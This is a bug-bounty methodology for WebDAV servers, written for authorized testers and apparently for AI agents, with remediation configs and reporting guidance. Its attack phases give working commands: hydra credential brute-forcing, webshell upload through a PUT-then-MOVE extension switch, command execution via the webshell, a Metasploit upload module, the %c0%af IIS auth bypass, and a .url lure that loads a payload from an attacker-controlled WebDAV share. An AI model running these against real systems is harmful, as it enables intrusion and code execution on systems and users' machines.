---
technology: "WebDAV (Web Distributed Authoring and Versioning)"
kind: bug-bounty-methodology
audience: ai-agent
family: web-platforms
layer: "WebDAV method surface (protocol-common: IIS WebDAV extension, Apache mod_dav, nginx dav module, Tomcat DAV servlets, product-native DAV endpoints, and the Windows WebClient client side)"
version: 1.0
last-refresh: "2026-12-15"
source: "upstream-only (owner-approved 2026-12-15): aw-junaid/bug-bounty (MIT; accessed 2026-12-15) — methodologies/web technologies/WebDAV.md + resources/cheatsheets/DavTest.md — rewritten not imported; command blocks re-grounded against the vault's davtest and cadaver tool notes and the Metasploit module sources; CVE material verified against MS09-020, MSRC/CISA KEV records (CVE-2025-33053, CVE-2026-21509), NVD/GHSA, and Check Point / Zscaler / Trellix primary research; per-server quirks verified against Microsoft Learn (IIS WebDAV), Apache mod_dav, nginx ngx_http_dav_module, and Tomcat DefaultServlet docs"
provenance: "upstream-only (owner-approved 2026-12-15): aw-junaid/bug-bounty (MIT; accessed 2026-12-15) + RFC 4918, MS09-020/MSRC/CISA advisory records, Check Point/Zscaler/Trellix campaign research, nginx/Apache/Tomcat/IIS upstream docs, Metasploit module sources; CVE anchors verified against primary advisories at write time; rewritten, not imported"
---

# WebDAV — bug bounty methodology

Companion overview: [[webdav]]. The protocol-common method: prove the verb set with one OPTIONS, map who can write, then turn a write into execution — plus one client-side family where *your* DAV server is the payload host. The server families' own surfaces are owned by [[iis]], [[web-server-apache]], [[web-server-nginx]] and [[tomcat]]; this file owns the DAV method layer that travels across all of them.

**Audience and rules of engagement.** Bug-bounty hunters and red teamers under written authorization. OPTIONS and PROPFIND are read-only and safe everywhere below. PUT, MKCOL, MOVE, COPY and DELETE are **state-changing**: the workflow is single-marker-file proofs with cleanup, never backdoor drops unless the rules of engagement explicitly name webshell deployment. Credential brute force is authorization-gated and serial. Placeholders are RFC 5737 (`198.51.100.x`) and `example.com` / `ATTACKER_IP` throughout.

## Where the money is (triage priority)

| Priority | Class | Typical shape | Severity |
|---|---|---|---|
| 1 | Unauthenticated write + armed handler | OPTIONS advertises PUT/MOVE on a directory whose extensions execute | Critical |
| 2 | Credentialed write with weak auth | Basic-auth DAV share, dictionary-credential or session reuse → webshell | Critical |
| 3 | PUT-then-MOVE extension switch | PUT of executables filtered, MOVE Destination never checked | Critical when it lands |
| 4 | Unauthenticated PROPFIND listing | 207 Multi-Status dumps the collection tree and properties | Medium–High (recon amplifier; High with sensitive content) |
| 5 | IIS 6-era auth bypass | CVE-2009-1535 `%c0%af` parent-dir ACL confusion (MS09-020) | High (bounded by IUSR_ rights) |
| 6 | Client-side chains | Attacker-operated DAV + WebClient working-directory side-load (CVE-2025-33053) or Office OLE fetch (CVE-2026-21509) | Critical (phishing-sim scope only) |
| 7 | DAV coerced authentication | Windows client forced to authenticate to your DAV host → NTLM relay | High (owned with the [[ntlm]] coercion material) |
| 8 | Server-scoped memory-safety bugs | e.g. CVE-2017-7269 ExplodingCan | Critical (owned by [[iis]]) |

The single sentence that organizes the phases: **the write verbs answer to the server's configuration, not the application's validation — so a DAV directory is a remote filesystem whose only questions are "who" and "does it execute."** Phases 1–2 are cheap, read-only, and pre-auth; Phase 3 is the payout core and is state-changing; Phases 4–5 are era routing and delivery infrastructure.

## Phase 1 — Discovery and fingerprint

**Precondition:** HTTP/HTTPS reach to a web target; no credentials.

```bash
nmap -p 80,443 --script http-webdav-scan,http-enum 198.51.100.10
nmap -p 80,443 --script http-methods --script-args http-methods.url-path=/webdav,http-methods.test-all=true 198.51.100.10
```
Expected output — the `http-methods` script prints the verb set and flags the risky ones:
```
| http-methods:
|   Supported methods: GET HEAD POST PUT DELETE MKCOL COPY MOVE PROPFIND
|   Potentially risky methods: PUT DELETE MKCOL COPY MOVE PROPFIND
|   WebDAV enabled
```

The one-request fingerprint (repeat per candidate directory — the DAV verbs are per-location, not per-host):

```bash
curl -s -X OPTIONS http://198.51.100.10/webdav/ -i | grep -iE '^allow|^dav|^ms-author-via'
# HTTP/1.1 200 OK
# Allow: OPTIONS, GET, HEAD, POST, PUT, DELETE, TRACE, COPY, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK
# DAV: 1,2
# MS-Author-Via: DAV        <- IIS WebDAV specifically
```

Read-only listing probe — PROPFIND with a Depth header:

```bash
curl -s -X PROPFIND http://198.51.100.10/ -H 'Depth: 1' --data '' -i | sed -n '1,12p'
# HTTP/1.1 207 Multi-Status        <- DAV live at this path
# Content-Type: text/xml; charset="utf-8"
# <D:multistatus xmlns:D="DAV:"> ... <D:href>/</D:href> ...
```

**Directory candidates** (DAV hides off the content wordlist more often than on it): `/webdav`, `/dav`, `/share`, `/remote.php/webdav` (Nextcloud/ownCloud legacy endpoint), `/remote.php/dav` (current Nextcloud), `/crx/repository` (AEM — see [[aem]]), `/exchange` (legacy Exchange). Run the OPTIONS/PROPFIND pair against each; a 405 on the root means nothing about a subdirectory.

**Per-server decision table** — sort the implementation before touching the write verbs:

| Fingerprint | Implementation | What gates the writes | Detail owned by |
|---|---|---|---|
| `MS-Author-Via: DAV` + IIS banner | IIS WebDAV extension | authoring rules, request filtering, app-pool filesystem rights | [[iis]] |
| `DAV: 1,2` + Apache banner | Apache mod_dav / mod_dav_fs | `<LimitExcept>` auth in the Location, filesystem perms | [[web-server-apache]] |
| Write verbs advertised, PROPFIND 405 | nginx ngx_http_dav_module | the `location`'s access rules; module not compiled in by default | [[web-server-nginx]] |
| DAV on a servlet-mapped path | Tomcat — DefaultServlet with `readonly=false`, or the WebdavServlet subclass | servlet init-params and container auth | [[tomcat]] |
| 401 with a Basic/Digest realm on DAV paths | product-native storage (Nextcloud, ownCloud) | product accounts | — |

**Decision point.** Write verbs present and unauthenticated → Phase 3 directly (highest payout). Write verbs behind auth → Phase 2 (scheme + credential attack), then Phase 3. PROPFIND only → work the 207 listings as disclosure, then move on — there is no write chain to escalate.

**Evidence to capture.** The verbatim OPTIONS response (verb set + DAV class + MS-Author-Via), one 207 listing, and the banner lines. That pair is the target map and the basis of every later claim.

## Phase 2 — Method and auth mapping

Know exactly what each verb does and what its failure codes mean before firing writes:

| Verb | Effect | Side effects | Response semantics worth recording |
|---|---|---|---|
| OPTIONS | capability advertisement | none | always safe; verb set is per-location |
| PROPFIND | list collection / properties | none (read) | 207 = DAV live; 403 = Depth/ACL quirk; 404 = wrong path |
| PROPPATCH | set properties/metadata | metadata write | rarely useful; not a content primitive |
| MKCOL | create collection | write | 201 created; 405 = already exists |
| PUT | upload/overwrite a resource | **write** | 201 created / 204 overwrite; 403 = filesystem or module deny; 405 = verb not enabled |
| COPY / MOVE | namespace ops via `Destination:` header | **write** | 201/204 success; Destination usually must be an absolute URI; 502 = cross-host destination refused |
| DELETE | remove resource | **write, destructive** | 204 success — cleanup verb, use it |
| LOCK / UNLOCK | class-2 locking | state | lock token in `If:` header; hijack only on broken implementations |

MOVE mechanics (the extension-switch primitive): `MOVE /webdav/a.txt` with `Destination: http://198.51.100.10/webdav/a.aspx` and `Overwrite: F`. A 201 or 204 means the file now carries the new extension without any content ever being filtered.

**Auth mapping.** A 401 carries `WWW-Authenticate: Basic|Digest|Negotiate` — that is the scheme. Basic and Digest answer to credential attacks; Negotiate/NTLM answers to the coercion material in [[ntlm]] rather than guessing. Credential testing is authorization-gated, serial, low-volume:

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt 198.51.100.10 http-get /webdav
```

Interactive verification with cadaver (the ftp-style DAV client — it prompts for credentials, then `ls` proves read and `mkcol` probes write):

```
cadaver http://198.51.100.10/webdav/
# dav:/webdav/> ls          → listing (read)
# dav:/webdav/> mkcol probe → 201 (write) — delete it again immediately
```

**Decision point.** Writable without credentials → Phase 3. Writable with credentials you hold (found, reused, or authorized-to-test) → Phase 3, severity framed by the auth boundary. Read-only DAV → enumerate the 207 listings for hidden paths and file properties, note the disclosure, move on.

**Evidence to capture.** The 401 + scheme header for every auth-gated path, the verb×status matrix you built, and — if creds are in play — one authenticated OPTIONS. Record which credentials are application accounts versus infrastructure accounts; the report's blast radius depends on it.

## Phase 3 — Write to execution

The ladder: prove write, learn what executes, then (only when authorized) one benign execution proof.

**Step 1 — capability matrix with davtest.** davtest creates its own `DavTestDir_*` collection, PUTs per-language test files (php, asp, aspx, jsp, cfm, cgi, pl and more), and — because each test file computes a value when interpreted — tells you which extensions both *land* and *execute*:

```bash
davtest -url http://198.51.100.10/webdav -auth user:password
# Created directory: DavTestDir_Kj3nF2
# Sending test files:
# .asp  -> SUCCESS (executable)
# .aspx -> SUCCESS (executable)
# .jsp  -> FAIL
# .txt  -> SUCCESS (not executable)
```

The `-move` mode PUTs everything as `.txt` and then MOVEs it to the executable extension — an extension that fails direct PUT but succeeds through `-move` is a filter gap, not a restriction:

```bash
davtest -url http://198.51.100.10/webdav -auth user:password -move
```

`-sendbd auto` plants the backdoors from the tool's `backdoors/` directory for every language that executed — **gated: only under rules of engagement that explicitly name webshell deployment.** `-cleanup` removes everything except backdoor files.

**Step 2 — manual chain with cadaver** (when you need the exact requests for the report):

```
dav:/webdav/> mkcol davtest
dav:/webdav/> cd davtest
dav:/webdav/davtest/> put /usr/share/webshells/aspx/cmdasp.aspx
dav:/webdav/davtest/> move cmdasp.aspx cmd.txt      # or the reverse: PUT .txt, MOVE to .aspx
dav:/webdav/davtest/> move cmd.txt cmd.aspx
```

Then the execution proof, if authorized — a single benign command:

```bash
curl -u user:password "http://198.51.100.10/webdav/davtest/cmd.aspx?cmd=whoami"
```

**Step 3 — Metasploit chain for IIS targets** (module verified in the framework source; it automates the PUT-`.txt`-then-MOVE-then-GET sequence):

```bash
use exploit/windows/iis/iis_webdav_upload_asp
set RHOSTS 198.51.100.10
set LHOST ATTACKER_IP
set PATH /webdav/shell.aspx
# uploads payload as .txt, MOVEs to .asp, requests it → session
```

**Execution ladder is per-server — dispatch to the owning units.** The IIS extension ladder (`.aspx .asp .ashx .asmx .asa .cer .soap` plus the `web.config` handler-hijack chain) is [[iis]] material; PHP execution through mod_php/mod_fcgid is [[web-server-apache]]; JSP/WAR execution is [[tomcat]]. The DAV-specific insight is only this: every upload-filter bypass those units document for multipart forms has a PUT-shaped twin, because the filter that would have stopped it is not in this code path at all.

**Remediation code pairs** — what the secure side looks like per server:

```apache
# VULNERABLE — DAV write verbs effectively unauthenticated
<Location /webdav>
    Dav On
</Location>
# no auth directives: anyone can PUT / MKCOL / MOVE
```

```apache
# SECURE — reads open, every write verb requires an account
<Location /webdav>
    Dav On
    AuthType Basic
    AuthName "WebDAV"
    AuthUserFile /etc/apache2/.htdav
    <LimitExcept GET HEAD OPTIONS PROPFIND>
        Require valid-user
    </LimitExcept>
</Location>
```

```xml
<!-- IIS — hard-deny the write verbs where DAV is not required at all -->
<security>
  <requestFiltering>
    <verbs>
      <add verb="PUT"    allowed="false" />
      <add verb="MOVE"   allowed="false" />
      <add verb="MKCOL"  allowed="false" />
      <add verb="DELETE" allowed="false" />
    </verbs>
  </requestFiltering>
</security>
<!-- where DAV must stay: authoring rules scoped to one authenticated group,
     and no script handler mapped in the DAV physical directory -->
```

```nginx
# nginx — dav verbs confined to an authenticated location with no script engine
location /dav/ {
    auth_basic            "dav";
    auth_basic_user_file  /etc/nginx/.htpasswd;
    dav_methods PUT MKCOL COPY MOVE;
    create_full_put_path  on;
}
# no fastcgi_pass / proxy_pass to any interpreter in this location
```

**Gating / evidence.** Every write test is state-changing: one marker file (`.txt`, obvious name), a readback GET, then DELETE — record the three status codes. If execution is armed and in scope: upload one webshell, run one read-only command (`whoami`), capture request + output, delete the artifact, and record the exact URL written and removed. Never leave backdoors; never iterate commands beyond the proof. A PUT 201 without execution is still a finding (arbitrary file write / defacement / poison stored files) — report it with its own impact framing rather than calling it RCE.

## Phase 4 — The IIS 6.0 era: MS09-020 authentication bypass (CVE-2009-1535)

Mechanism (verified against Microsoft Security Bulletin MS09-020 and NVD): the WebDAV extension mishandled the decoding of specially crafted URLs. Inserting an overlong-UTF-8 slash — `%c0%af` — into the path makes WebDAV normalize the URL such that the configuration/ACL check is made against the **parent** directory (typically anonymous) while the content served comes from the **protected child**. Directories gated at the IIS level with Basic/Digest/NTLM become listable, readable, and — where the anonymous account has filesystem rights — writable.

```bash
curl -s -X PROPFIND http://198.51.100.10/printers/ -i | head -5           # 401 Unauthorized (control)
curl -s -X PROPFIND "http://198.51.100.10/%c0%afprinters/" -i | head -5    # 207 Multi-Status = vulnerable
```

Honest gates to carry into any claim — all from the bulletin itself, and the difference between a real finding and an over-report:

- **WebDAV was not enabled by default on IIS 6.0** (Windows Server 2003) — an exposed box means an administrator turned it on.
- **The bypass defeats the IIS configuration check, not filesystem ACLs.** The attacker is bounded by the anonymous account's (IUSR_) filesystem rights — read-only by default, with an explicit deny-write access-control entry on IIS 6.0 unless overridden.
- The vulnerable pattern needs all of: WebDAV enabled, an IIS-permission-protected subfolder, an anonymous parent, and IUSR_ filesystem access to the protected content. Forms-authentication-only applications do not present the pattern.
- Fixed in MS09-020 (June 2009); the same flaw is also tracked as CVE-2009-1676, and the sibling CVE-2009-1122 is the IIS 5.0 variant. Original disclosure by Kingcope.
- Where it lives now: EOL Windows 2003-era boxes in acquired networks and OT perimeters. The same generation's PROPFIND overflow, CVE-2017-7269 "ExplodingCan", is owned by [[iis]].

Metasploit scanner (module verified in the framework source; both module paths resolve in the current tree):

```bash
use auxiliary/scanner/http/ms09_020_webdav_unicode_bypass
# (the older path auxiliary/scanner/http/dir_webdav_unicode_bypass also resolves)
set RHOSTS 198.51.100.10
run
```

**Evidence to capture.** The control 401 and the `%c0%af` 207 side by side, plus the banner proving the IIS version generation. State the IUSR_-bounded impact explicitly — claiming full compromise here is the classic over-report.

## Phase 5 — The client side: your DAV server as the payload host

Windows' WebClient service (the WebDAV mini-redirector) mounts DAV URLs as UNC paths; `\\ATTACKER_IP@ssl@443\DavWWWRoot\share` is TLS DAV on 443. Two verified 2025–2026 chains ride it — this is phishing-simulation scope, never an uninvited-server technique.

**CVE-2025-33053 — Windows internet-shortcut RCE** (discovered by Check Point; exploited in the wild by Stealth Falcon). A `.url` internet-shortcut file sets `URL=` to a legitimate diagnostics binary (`iediagcmd.exe`) and `WorkingDirectory=` to the attacker's WebDAV share. iediagcmd launches its diagnostic children (route.exe, ipconfig.exe, netsh.exe) through the .NET `Process.Start()` API, which resolves executables from the **current working directory first** — a `route.exe` planted in the DAV share runs instead of System32's, with nothing dropped to disk at the first stage. `CustomShellHost.exe` is the documented sibling binary for the same working-directory trick. Patched June 10, 2025 (Important, CVSS 8.8, CWE-73); CISA KEV-added 2025-06-10 with a 2025-07-01 federal remediation deadline; the affected set spans the Windows 10/11 and Server 2016–2025 lines. Metasploit carries `exploit/windows/fileformat/unc_url_cve_2025_33053` (verified in the framework source — it generates the `.url`, optionally hosts the payload on a WebDAV share, and captures hashes). The shape of the lure:

```ini
[InternetShortcut]
URL=C:\Windows\System32\iediagcmd.exe
WorkingDirectory=\\ATTACKER_IP@ssl@443\DavWWWRoot\share\
ShowCommand=7
```

**CVE-2026-21509 — Microsoft Office OLE security-feature bypass** (out-of-band patch 2026-01-26; exploited in the wild within days by APT28 / UAC-0001). A weaponized RTF or DOC embedding an OLE object (a Shell.Explorer ActiveX control in the documented campaigns) bypasses Office's OLE security restrictions and fetches the next stage over HTTP/WebDAV **without any macros**. The documented chain then: COM-object hijacking of CLSID `{D9144DCD-E998-4ECA-AB6A-DCD83CCBA16D}`, a `OneDriveHealth` scheduled task that restarts explorer.exe to load the hijacked object, shellcode extracted from a PNG, and a Covenant implant beaconing through a legitimate cloud-storage domain. CISA KEV-added 2026-01-26; affected Office 2016 through Microsoft 365 Apps. For the DAV operator this is the demand side of the same primitive: any attacker-operated HTTP/DAV host is the fetch target.

**Coercion cousin (inbound).** Forcing a Windows client's WebClient to authenticate to your host leaks NTLM material over HTTP — the relay surface is owned by the [[ntlm]] and [[sccm]] material; a DAV listener is one of the standard capture hosts for it.

**Attacker-side servers** (tools named in prose; the tools vault carries their pages): wsgiDAV — the Python WebDAV server, anonymous or authenticated modes, the quickest pure-DAV host; goshs — single-binary HTTP/S + WebDAV + upload modes plus credential-capture listeners (SMB/LDAP/DNS/SMTP), when the DAV share and the callback catches should be one host. Serve on 443 with a valid certificate: both the `@ssl@443` UNC form and the Office fetch chain behave better over TLS.

## Scope and noise discipline — what NOT to do at volume

- **PUT/MKCOL/MOVE/DELETE are state-changing.** One marker file, readback, DELETE. `-sendbd` only under rules of engagement that explicitly name webshell deployment. Never leave an executable artifact behind — record the exact path you wrote and removed.
- **PROPFIND is read-only but Depth: 1 on a large tree is real traffic.** Scope the listing to the DAV directory, not a recursive walk of the server.
- **Credential brute force** against DAV Basic/Digest is authorization-gated, serial, and low-volume; one working login is the evidence.
- **No payload floods, no webshell command iteration** beyond the single benign proof, no staging of post-exploitation tooling through the DAV write.
- **Client-side chains (Phase 5) live only inside authorized phishing-simulation scope** — generating `.url` lures and observing a real user's WebClient is a human-subject action.

## Verified CVE quick table

| Surface | CVE | Problem (attacker view) | Fixed / status |
|---|---|---|---|
| Windows WebClient / internet shortcuts | CVE-2025-33053 | WorkingDirectory on a `.url` points at attacker WebDAV; iediagcmd.exe side-loads route.exe via the `Process.Start()` CWD search order — network RCE (UI:R); CWE-73; CVSS 8.8; exploited in the wild (Stealth Falcon) | June 10, 2025 cumulative updates; CISA KEV 2025-06-10, due 2025-07-01 |
| Microsoft Office OLE handling | CVE-2026-21509 | Security-feature bypass: embedded OLE object fetches next stage over HTTP/WebDAV without macros; APT28/UAC-0001 chains pair it with COM hijack, OneDriveHealth task, PNG-steg shellcode, Covenant C2 | out-of-band update 2026-01-26; CISA KEV 2026-01-26; Office 2016 → M365 Apps |
| IIS 5.1/6.0 WebDAV extension | CVE-2009-1535 (also tracked as CVE-2009-1676; sibling CVE-2009-1122 on IIS 5.0) | `%c0%af` overlong-slash URL makes WebDAV apply the parent's anonymous configuration while serving the protected child — auth bypass bounded by IUSR_ filesystem ACLs | MS09-020, June 2009 |
| IIS 6.0 WebDAV PROPFIND overflow | CVE-2017-7269 "ExplodingCan" | stack overflow in WebDAV `ScStoragePathFromUrl` — RCE on EOL-unpatched Server 2003 R2 | owned in depth by [[iis]] |

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*; a claim you attacked and could not break is evidence, a checklist you ticked is not.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The DAV verb set includes write verbs on some reachable path | every OPTIONS on every candidate directory answers without PUT/MKCOL/MOVE in `Allow`, and direct verb requests 405 |
| An unauthenticated (or credential-holding) principal can write | every PUT/MKCOL returns 401/403 for anonymous and all authorized-to-test credentials; MOVE never succeeds |
| A written file executes | every uploaded extension is served as static content (raw source visible, nothing computes); the owning server unit's execution checks fail |
| The PUT filter can be stepped around with MOVE | PUT of executables and PUT-`.txt`-then-MOVE fail identically (both 403/405, or MOVE blocked at the verb level) |
| PROPFIND discloses collection contents unauthenticated | every Depth variant answers 401/403 |
| The box is an MS09-020 candidate | the version postdates MS09-020, or the protected-subdir-under-anonymous-parent pattern does not exist (forms auth), or `%c0%af` returns the same 401 as the control |

Two claims rarely closable from outside: whether endpoint fleets still run WebClient (a deployment fact — name it as the client-side precondition), and whether a DAV-authenticated principal's filesystem rights are truly bounded to IUSR_ (assert the write capability you proved, not the rights you inferred).

## Tool map (named in prose)

nmap NSE scripts (`http-webdav-scan`, `http-methods`, `http-enum`) for discovery; curl and Burp Repeater for raw verb work (Intruder for bounded extension matrices); davtest — the capability prober: `-auth` for credentialed shares, `-move` for the rename trick, `-sendbd` gated, `-cleanup` for artifacts; cadaver — the interactive ftp-style DAV client for manual chains and cleanup; hydra for authorization-gated Basic/Digest credential testing; Metasploit — `exploit/windows/iis/iis_webdav_upload_asp` (PUT→MOVE→GET chain), `auxiliary/scanner/http/ms09_020_webdav_unicode_bypass` (the older `dir_webdav_unicode_bypass` path also resolves), `exploit/windows/fileformat/unc_url_cve_2025_33053` (`.url` lure + DAV payload host); attacker-side servers wsgiDAV and goshs; wordlist/extension lists from the standard SecLists-style collections. The tools vault carries the davtest and cadaver reference pages — this methodology is their use-case story.

## Reporting

1. **Title — impact first.** "Unauthenticated WebDAV write → webshell execution on /webdav" or "WebDAV PUT allows arbitrary file write into the web root", never "WebDAV enabled".
2. **Preconditions and boundary.** Which directory, which principal (anonymous vs credentialed), which handler executed — and for IIS 6-era claims, the IUSR_-bounded impact stated explicitly.
3. **Steps / PoC.** The OPTIONS → 207 → PUT/MOVE/GET triplet, one benign file, exact status codes, cleanup confirmation.
4. **Evidence.** Verb matrix, the marker-file lifecycle (write/readback/delete), the single command output if execution was in scope. Redact any listed content from 207s that includes internal filenames.
5. **Remediation.** Per-server: verb denial or authenticated `<LimitExcept>` (Apache), authoring rules + request filtering (IIS), dav verbs confined to an authenticated location with no interpreter (nginx); no script handler mapped in any DAV-servable directory; patch endpoints for the KEV client-side items where the client fleet is in scope.

## References

- RFC 4918 — HTTP Extensions for Web Distributed Authoring and Versioning (methods, Depth, 207 Multi-Status, class 1/2) — https://datatracker.ietf.org/doc/html/rfc4918
- Microsoft Security Bulletin MS09-020 — IIS 5.0 / 5.1 / 6.0 WebDAV Authentication Bypass (CVE-2009-1122, CVE-2009-1535; gates: WebDAV off by default on 6.0, ACL bounding, IUSR_ deny-write) — https://learn.microsoft.com/en-us/security-updates/securitybulletins/2009/ms09-020
- NVD — CVE-2009-1535 — https://nvd.nist.gov/vuln/detail/CVE-2009-1535
- MSRC — CVE-2025-33053, Internet Shortcut Files Remote Code Execution (CWE-73, CVSS 8.8, Exploitation Detected) — https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33053
- CVE Program record — CVE-2025-33053 (per-build affected ranges) — https://www.cve.org/CVERecord?id=CVE-2025-33053
- CISA Known Exploited Vulnerabilities Catalog — CVE-2025-33053 (added 2025-06-10, due 2025-07-01) — https://www.cisa.gov/known-exploited-vulnerabilities-catalog
- Check Point Research — Stealth Falcon's exploitation of the Microsoft zero day (iediagcmd.exe / `Process.Start()` working-directory mechanism, `@ssl@443` UNC form, CustomShellHost.exe sibling) — https://research.checkpoint.com/2025/stealth-falcon-zero-day/
- Zscaler ThreatLabz — APT28 Operation Neusploit, CVE-2026-21509 RTF exploit chain — https://www.zscaler.com/blogs/security-research/apt28-leverages-cve-2026-21509-operation-neusploit
- Trellix — APT28 campaign leveraging CVE-2026-21509 and cloud C2 (OLE bypass mechanics, CLSID {D9144DCD-E998-4ECA-AB6A-DCD83CCBA16D}, OneDriveHealth task, PNG steganography, Covenant) — https://www.trellix.com/blogs/research/apt28-stealthy-campaign-leveraging-cve-2026-21509-cloud-c2/
- CISA Known Exploited Vulnerabilities Catalog — CVE-2026-21509 (added 2026-01-26) — https://www.cisa.gov/known-exploited-vulnerabilities-catalog
- NVD — CVE-2026-21509 — https://nvd.nist.gov/vuln/detail/CVE-2026-21509
- Microsoft Learn — IIS WebDAV install and configuration — https://learn.microsoft.com/en-us/iis/publish/using-webdav/
- Apache httpd — mod_dav documentation — https://httpd.apache.org/docs/2.4/mod/mod_dav.html
- nginx — ngx_http_dav_module (PUT, DELETE, MKCOL, COPY, MOVE only; not built by default) — https://nginx.org/en/docs/http/ngx_http_dav_module.html
- Apache Tomcat — DefaultServlet documentation (`readonly` init-parameter, write rejection by default) — https://tomcat.apache.org/tomcat-9.0-doc/default-servlet.html
- Metasploit module source — exploit/windows/iis/iis_webdav_upload_asp — https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/windows/iis/iis_webdav_upload_asp.rb
- Metasploit module source — auxiliary/scanner/http/ms09_020_webdav_unicode_bypass — https://github.com/rapid7/metasploit-framework/blob/master/modules/auxiliary/scanner/http/ms09_020_webdav_unicode_bypass.rb
- Metasploit module source — exploit/windows/fileformat/unc_url_cve_2025_33053 — https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/windows/fileformat/unc_url_cve_2025_33053.rb
- Nmap NSE documentation — http-webdav-scan — https://nmap.org/nsedoc/scripts/http-webdav-scan.html
